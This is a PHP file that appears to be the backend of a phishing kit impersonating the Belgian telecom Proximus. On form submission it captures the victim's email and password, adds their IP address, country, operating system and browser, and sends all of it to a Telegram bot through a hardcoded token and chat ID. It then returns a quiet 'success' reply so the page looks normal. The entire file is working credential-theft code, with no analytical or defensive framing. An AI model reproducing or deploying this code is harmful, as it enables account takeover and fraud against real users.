<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}
error_reporting(0);

function get_user_ip() {
    $client  = @$_SERVER['HTTP_CLIENT_IP'];
    $forward = @$_SERVER['HTTP_X_FORWARDED_FOR'];
    $remote  = $_SERVER['REMOTE_ADDR'];
    if(filter_var($client, FILTER_VALIDATE_IP)) { $ip = $client; } 
    elseif(filter_var($forward, FILTER_VALIDATE_IP)) { $ip = $forward; } 
    else { $ip = $remote; }
    return $ip;
}

function get_user_os() { 
    $user_agent = $_SERVER['HTTP_USER_AGENT'];
    $os_platform = "Unknown OS Platform";
    $os_array = array(
        '/windows nt 10/i'     =>  'Windows 10',
        '/windows nt 6.3/i'     =>  'Windows 8.1',
        '/windows nt 6.2/i'     =>  'Windows 8',
        '/windows nt 6.1/i'     =>  'Windows 7',
        '/windows nt 6.0/i'     =>  'Windows Vista',
        '/windows nt 5.2/i'     =>  'Windows Server 2003/XP x64',
        '/windows nt 5.1/i'     =>  'Windows XP',
        '/windows xp/i'         =>  'Windows XP',
        '/windows nt 5.0/i'     =>  'Windows 2000',
        '/windows me/i'         =>  'Windows ME',
        '/win98/i'              =>  'Windows 98',
        '/win95/i'              =>  'Windows 95',
        '/win16/i'              =>  'Windows 3.11',
        '/macintosh|mac os x/i' =>  'Mac OS X',
        '/mac_powerpc/i'        =>  'Mac OS 9',
        '/linux/i'              =>  'Linux',
        '/ubuntu/i'             =>  'Ubuntu',
        '/iphone/i'             =>  'iPhone',
        '/ipod/i'               =>  'iPod',
        '/ipad/i'               =>  'iPad',
        '/android/i'            =>  'Android',
        '/blackberry/i'         =>  'BlackBerry',
        '/webos/i'              =>  'Mobile'
    );
    foreach ($os_array as $regex => $value) { 
        if (preg_match($regex, $user_agent)) { $os_platform = $value; }
    }   
    return $os_platform;
}

function get_user_browser() {
    $user_agent = $_SERVER['HTTP_USER_AGENT'];
    $browser = "Unknown Browser";
    $browser_array = array(
        '/msie/i'       =>  'Internet Explorer',
        '/firefox/i'    =>  'Firefox',
        '/safari/i'     =>  'Safari',
        '/chrome/i'     =>  'Chrome',
        '/opera/i'      =>  'Opera',
        '/netscape/i'   =>  'Netscape',
        '/maxthon/i'    =>  'Maxthon',
        '/konqueror/i'  =>  'Konqueror',
        '/mobile/i'     =>  'Handheld Browser'
    );
    foreach ($browser_array as $regex => $value) { 
        if (preg_match($regex, $user_agent)) { $browser = $value; }
    }
    return $browser;
}

function get_user_country() {
    $details = json_decode(@file_get_contents("http://www.geoplugin.net/json.gp?ip=". get_user_ip()));
    return ($details && $details->geoplugin_countryName) ? $details->geoplugin_countryName : "Unknown";
}

if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    $username = isset($_POST['username']) ? $_POST['username'] : 'N/A';
    $password = isset($_POST['password']) ? $_POST['password'] : 'N/A';

    $message = '[💜] +1 PROXIMUS [💜]' . "\r\n\n";
    $message .= '❗️ E-mail : ' . $username . "\r\n\n";
    $message .= '❗️ Mot de passe : ' . $password . "\r\n\n";
    $message .= '[🤖] TIERS [🤖]' . "\r\n\n";
    $message .= '🤖 IP : ' . get_user_ip() . "\r\n";
    $message .= '🤖 Pays : ' . get_user_country() . "\r\n";
    $message .= '🤖 Systeme : ' . get_user_os() . "\r\n";
    $message .= '🤖 Navigateur : ' . get_user_browser() . "\r\n";

    // Telegram Bot Settings
    $token = "8650505336:AAEmzXNMygekDylet8nP4L-p_oa4v3Sta1c";
    $chat_id = "5697081578";
    
    // Use CURL for better reliability
    $url = "https://api.telegram.org/bot$token/sendMessage";
    $data = [
        'chat_id' => $chat_id,
        'text' => $message
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);

    // Return success for AJAX
    echo json_encode(['status' => 'success']);
    exit;
}
?>